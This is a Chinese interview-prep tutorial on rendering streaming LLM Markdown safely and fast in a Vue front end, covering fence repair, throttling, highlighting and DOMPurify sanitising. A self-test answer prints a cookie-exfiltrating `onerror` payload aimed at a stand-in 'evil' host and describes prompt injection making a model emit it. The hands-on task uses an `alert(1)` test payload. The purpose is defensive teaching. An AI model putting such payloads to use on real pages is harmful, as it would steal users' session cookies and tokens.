# Markdown 与代码渲染：让半成品也能像成品

> 模块：前端 AI 实战 ｜ 阅读约 15 分钟 ｜ 面试相关度 ★★★★☆ ｜ 关键词：流式 Markdown、代码高亮、DOMPurify、XSS、渲染节流

## 一句话答案

LLM 的输出是"逐字长出来的不可信 Markdown"，渲染层要同时解决三件事：流式中途语法不完整但不崩、每次重渲染足够快、任何输出都不能变成 XSS；主流方案是"节流后全量解析 + 修复未闭合结构 + DOMPurify 清洗 + 高亮/公式/Mermaid 延后到流结束"。

## 面试官为什么问这个

这是"前端能不能兜住 AI 输出"的分水岭。面试官想确认：

- 你知道 Markdown 在流式场景下会处于**非法中间态**，而不是只会 `v-html`；
- 你理解性能瓶颈在哪（解析 O(n²)、高亮异步、长列表布局）；
- 你有安全意识：模型输出等价于"用户可控内容"，`v-html` 直出就是 XSS 漏洞。

这题答得清楚，说明你既写过渲染层，也踩过真实的坑；追问通常会落到"代码块突然变粗怎么办""表格为什么会闪""Mermaid 什么时候渲染"这些具体现象上。

## 机制拆解

### 流式 Markdown 的四个典型中间态

任意时刻截断，文本都可能处于非法状态：

````text
1. 这是**加粗            ← ** 未闭合，后面全被当成粗体，整段“变粗”
| 模型 | 延迟 |           ← 缺分隔行时退化成段落，分隔行到达后又“跳”成表格
| --- | --- |
| GPT
```ts                     ← 围栏未闭合，后面所有内容被吞进代码块
见[官方文档](https://      ← 链接没写完，渲染成半截锚点
````

### 方案对比：全量重渲染 vs 增量解析

| 方案 | 做法 | 优点 | 代价 |
| --- | --- | --- | --- |
| 全量重渲染 | 每次拿到累积全文，整段 parse + render | 实现简单，语义始终正确 | O(n²)：答案 10KB 时已经产生约 500 次全量解析 |
| 分块解析 | 按顶层块切分，已完成块缓存 HTML，只重解析最后一块 | 近似 O(n) | 块边界会变（空行可能被后文吞掉），需要"稳定边界"判定 |
| 纯文本尾部 | 已稳定部分渲染 Markdown，最后 1–2 行按纯文本显示 | 完全无闪烁 | 尾部样式突然切换，体验略割裂 |

经验值：单条回答在 5–20KB 以内，节流后的全量解析通常在 1–3ms/次，用户无感；超过这个量级（长报告、代码生成）再上分块缓存。不要一上来就做增量解析，先量再优化。

落地顺序是：节流（rAF / 50ms）→ 修复未闭合结构（补围栏、补表格分隔行）→ 全量 `md.render()` → `DOMPurify.sanitize()` → 仅当 HTML 变化时才写入 DOM，这一步能省掉大量无意义重排。

### 未闭合结构的修复策略

| 结构 | 修复方式 | 风险 |
| --- | --- | --- |
| 代码围栏 ``` | 统计出现次数，奇数则末尾补一个 ``` | 低；补上后块能正常闭合 |
| 表格 | 最后一个 `|` 块若只有表头行，插一行 `| --- |` | 中；列数要靠数 `|` 推断，多行数据中途到达会重排 |
| 粗体/斜体 | 不建议自动补 | 高；`**` 数量判断不准会把正文误伤 |
| 链接/图片 | 正则截断不完整的 `](` | 低；可先显示为纯文本 |
| 行内公式 `$` | 流式阶段不解析，结束后统一渲染 | 低 |
| 列表 | 不做特殊处理 | 低；列表被打断通常只影响最后一项 |

工程上最常见的做法是**双层防御**：解析前补围栏，渲染中用 CSS 兜底（`code` 块加 `overflow:auto`、表格加 `table-layout: fixed` 防抖动），渲染后对比 HTML。

> 面试视角：能说出"补围栏 + CSS 兜底 + HTML 比对"三层防御，并解释流式阶段为何不做全量高亮，说明你真处理过中间态。

### 代码高亮：shiki 为主，注意异步与缓存

- `highlight.js` 同步、体积可控（可按语言注册），适合"立刻要结果"的场景；`shiki`（TextMate 语法 + VS Code 主题）颜色最准，但初始化异步、全量语言包很大。
- 实践：按 `lang` 动态 `import` 语法，`codeToHtml` 结果按 `lang + hash(code)` 做 LRU 缓存；流式过程中**不对最后一块做高亮**（代码每 50ms 都在变，高亮纯属浪费），等 `onDone` 或该块出现后续块时再高亮一次。注意 shiki 输出的 HTML 虽由库生成可信，但含内联 `style`，与 DOMPurify 默认白名单冲突，需 `ADD_ATTR: ['style']` 或先 sanitize 再替换占位符。

```ts
const cache = new Map<string, string>()
let hl: import('shiki').Highlighter | null = null

export async function highlight(code: string, lang: string) {
  const key = `${lang}:${code}`
  const hit = cache.get(key)
  if (hit) return hit
  hl ??= await (await import('shiki')).createHighlighter({
    themes: ['github-dark'], langs: ['ts', 'js', 'vue', 'bash', 'json'],
  })
  try { await hl.loadLanguage(lang as never) } catch { lang = 'text' }
  const html = hl.codeToHtml(code, { lang, theme: 'github-dark' })
  if (cache.size > 200) cache.delete(cache.keys().next().value!)
  return cache.set(key, html).get(key)!
}
```

### 复制按钮与交互细节

不要在 Markdown 渲染结果里注入带闭包的按钮（`v-html` 不支持），正确做法是**事件委托**：

```ts
container.addEventListener('click', async (e) => {
  const btn = (e.target as HTMLElement).closest<HTMLElement>('[data-copy]')
  if (!btn) return
  const code = btn.closest('pre')?.querySelector('code')?.textContent ?? ''
  await navigator.clipboard.writeText(code)
  btn.dataset.copied = '1'
  setTimeout(() => delete btn.dataset.copied, 1500)
})
```

按钮本身在渲染后统一插入：给每个 `pre` 追加工具栏节点。注意 `navigator.clipboard` 只在安全上下文（HTTPS / localhost）可用，降级方案是隐藏按钮而不是报错。

### 表格、公式与 Mermaid 的时机

- **表格**：只要表头 + 分隔行到齐就能渲染；列数变化会导致整表重排，用 `table-layout: fixed` + 固定列宽可减少跳动。
- **KaTeX**：`$$...$$` 在流式中经常只有左半边。做法是流式阶段把公式当普通文本（或加浅色背景占位），`onDone` 后统一 `renderMathInElement`。行内 `$` 与价格符号冲突，建议约定 `\(...\)` 或在解析器里要求两侧不是数字。
- **Mermaid**：语法不完整会直接抛错，且渲染成本高（几百毫秒）。只在"该代码块已闭合且流已结束"时渲染，失败则回退成代码块 + "渲染失败"提示，不要白屏。

### 超长回答的性能

| 手段 | 解决的问题 | 备注 |
| --- | --- | --- |
| rAF / 50ms 节流 | 高频重解析 | 必做 |
| HTML 字符串比较后再写 DOM | 无意义的 innerHTML 替换 | 便宜且有效 |
| 按消息虚拟滚动 | 历史消息过多导致 DOM 节点爆炸 | 以"消息"为虚拟单元，不要按行 |
| `content-visibility: auto` | 视口外长消息的布局/绘制 | 对历史消息收益明显 |

### XSS：模型输出 = 不可信输入

三个来源都要防：模型直接输出的 HTML、用户粘贴的内容被回显、检索到的外部文档。防线是：默认 `html: false` 转义原始 HTML，`DOMPurify.sanitize` 走白名单，`FORBID_ATTR` 显式禁 `onerror/onload/onclick`，外链统一加 `target="_blank" rel="noopener noreferrer"`（完整写法见下方工程落地代码）。

- `javascript:`、`data:text/html` 链接要过滤，DOMPurify 默认处理，但自定义 `ALLOWED_URI_REGEXP` 时别放松。
- 图片走代理域名，避免 `referer` 泄露和混合内容；`<img onerror>` 是经典 payload。
- 如果用了 `v-html`，确保容器内不依赖 Vue 事件，交互一律事件委托。

> 面试视角：把"模型输出 = 用户输入"当作安全前提，能讲清转义、白名单、外链 `rel` 三道防线，是 AI 前端与普通前端的分水岭。

## 工程落地

```ts
// markdown.ts
import MarkdownIt from 'markdown-it'
import DOMPurify from 'dompurify'

const md = new MarkdownIt({ html: false, linkify: true, breaks: true })
md.renderer.rules.link_open = (t, i, o, _e, self) => {
  t[i].attrSet('target', '_blank')
  t[i].attrSet('rel', 'noopener noreferrer nofollow')
  return self.renderToken(t, i, o)
}

export function repair(src: string): string {
  let out = src
  if ((out.match(/^```/gm) ?? []).length % 2 === 1) out += '\n```'

  // 表格：最后一块以 | 开头但缺少分隔行时补上
  const lines = out.split('\n')
  let end = lines.length - 1
  while (end >= 0 && !lines[end].trim()) end--
  let start = end
  while (start >= 0 && lines[start].trim().startsWith('|')) start--
  const block = lines.slice(start + 1, end + 1)
  if (block.length === 1 && !block[0].includes('---')) {
    const cols = block[0].split('|').filter((s) => s.trim()).length
    lines.splice(end + 1, 0, '|' + ' --- |'.repeat(Math.max(cols, 1)))
    out = lines.join('\n')
  }
  return out
}

export function toHtml(src: string): string {
  return DOMPurify.sanitize(md.render(repair(src)), {
    ADD_ATTR: ['target', 'rel'],
    FORBID_TAGS: ['style', 'iframe', 'form'],
    FORBID_ATTR: ['onerror', 'onload', 'onclick'],
  })
}
```

```ts
// MarkdownView.vue <script setup lang="ts">
import { onBeforeUnmount, ref, watch } from 'vue'
import { toHtml } from './markdown'

const props = defineProps<{ text: string; streaming?: boolean }>()
const html = ref('')
let raf = 0, last = ''

function flush() {
  raf = 0
  const next = toHtml(props.text)
  if (next !== last) { last = next; html.value = next }
}

watch(() => props.text, () => { if (!raf) raf = requestAnimationFrame(flush) })
watch(() => props.streaming, (s) => { if (!s) flush() })   // 流结束补最后一帧
onBeforeUnmount(() => cancelAnimationFrame(raf))
</script>

<template>
  <div class="md-body" v-html="html" />
</template>
```

CSS 兜底（防抖动的关键，常被忽略）：

```css
.md-body pre{overflow-x:auto} .md-body table{table-layout:fixed;width:100%} .md-body code{word-break:break-word}
```

## 常见误区

1. **"Markdown 解析对性能影响最大"** → 10KB 以内解析是毫秒级，真正的成本是 innerHTML 重排和高亮；先节流和比较，再做分块。
2. **"每次都用完整答案重新渲染最简单也最好"** → 简单是真的，但答案超过约 20KB 后每次全量解析 + 布局会开始掉帧，需要缓存已完成块。
3. **"模型输出是可信的，可以直接 v-html"** → 模型会被提示词注入操控输出 `<img onerror>`，等价于用户可控 HTML，必须 sanitize。
4. **"代码高亮应该在每个 token 都做一次"** → 流式过程中做高亮纯浪费 CPU，最后一块应当延后到稳定后再高亮。
5. **"Mermaid 可以边流边渲染"** → 语法不完整会抛错、成本高、还会闪，正确时机是代码块闭合且流结束。

## 面试怎么答

**30 秒版**：流式 Markdown 的核心矛盾是"语法不完整的中间态不能崩"。我会用节流后的全量解析，解析前补未闭合的代码围栏和表格分隔行，渲染后 DOMPurify 清洗再加链接安全属性；代码高亮用 shiki 异步按需加载并按内容缓存，流式期间不高亮最后一块；超过一定长度再对已完成块缓存 HTML。

- **3 分钟版（结论先行 + 取舍）**：结论：先保证正确与安全，再谈性能；流式渲染的分层是"修复 → 解析 → 清洗 → 比较 → 写入"。
- 正确性：未闭合围栏补齐；表格缺分隔行补齐；粗体斜体不自动补，尾部降级纯文本；Mermaid/KaTeX 延后。
- 性能：rAF 节流 + HTML 字符串比较；全量解析在 5–20KB 内够用，超出再按块缓存；长会话用消息级虚拟滚动。
- 安全：默认 `html: false`，DOMPurify 白名单，外链 `noopener noreferrer`，图片走代理。
- 取舍：全量解析实现快、语义稳，但 O(n²)；分块解析快但块边界判定复杂，容易在空行/围栏上出错；没有压倒性方案，看回答长度和团队成本。

## 自测题

**1. 流式输出到一半，用户看到整段文字突然变粗，原因是什么？怎么处理？**

<details><summary>看答案</summary>
模型输出了一个未闭合的 `**`，解析器把后续内容都当作粗体。处理方式：不在流式阶段自动补 `**`（易误伤），而是把最后一个未闭合的强调段落降级为纯文本，或在检测到尾部有奇数个 `**` 时转义最后一个；更好的做法是把"最后一段未稳定文本"整体按纯文本渲染，稳定后再交回 Markdown 渲染器。
</details>

**2. 为什么 `v-html` 渲染 AI 输出必须经过 DOMPurify？攻击路径是什么？**

<details><summary>看答案</summary>
模型输出受用户输入影响（提示词注入），可能包含 `<img src=x onerror=fetch('//evil?c='+document.cookie)>`。`v-html` 会直接执行，脚本可窃取 token、发起请求。攻击路径是"用户输入 → 模型复述 → DOM 注入"。防线：`html: false` + DOMPurify 白名单 + CSP + 禁止 `on*` 属性。
</details>

**3. shiki 和 highlight.js 该怎么选？流式场景下高亮要注意什么？**

<details><summary>看答案</summary>
shiki 颜色准、主题一致，但初始化异步、全量语言包大，需按语言动态加载并缓存；highlight.js 同步、体积可控但精度和主题较弱。流式中不要对"正在增长的最后一块"做高亮，等代码块闭合或流结束再高亮一次，否则每帧都做无意义的高成本计算。
</details>

**4. 一条 30KB 的报告在页面上滚动卡顿，你的优化顺序是？**

<details><summary>看答案</summary>
先确认是否在流式期间重复解析/写入（节流 + HTML 比较 + 流结束冻结）；再看历史消息 DOM 节点数量，按消息做虚拟滚动；给视口外消息加 `content-visibility: auto`；减少高亮与 KaTeX 的重算；最后才考虑把解析挪进 Web Worker。顺序原则：先消除重复工作，再减少 DOM 规模，最后才并行化。
</details>

## 动手任务

做一个 `MarkdownView` 组件，接入上一节的 `streamChat()`：

1. 用 rAF 节流渲染，并在流结束后补一帧；
2. 实现 `repair()`，覆盖未闭合的代码围栏和缺分隔行的表格；
3. 接入 `markdown-it` + `DOMPurify`，外链自动加 `target/rel`；
4. 给每个代码块加复制按钮（事件委托，不使用内联 `onclick`），并用一段故意包含 `<img src=x onerror=alert(1)>`、未闭合围栏和半张表的假数据验证。

验收标准：

- 注入的 `onerror` 不执行，DOM 中不存在 `on*` 属性；
- 流式过程中不出现"整段变粗"和"表格闪成段落"；
- 代码块复制可用，非 HTTPS 下按钮隐藏而非报错；用 Performance 面板确认 30 秒流式期间的 long task 数量明显少于未节流版本（给出前后对比截图或数据）。

## 下一节

[下一节：AI 交互设计与体验](./03-AI交互设计与体验.md)
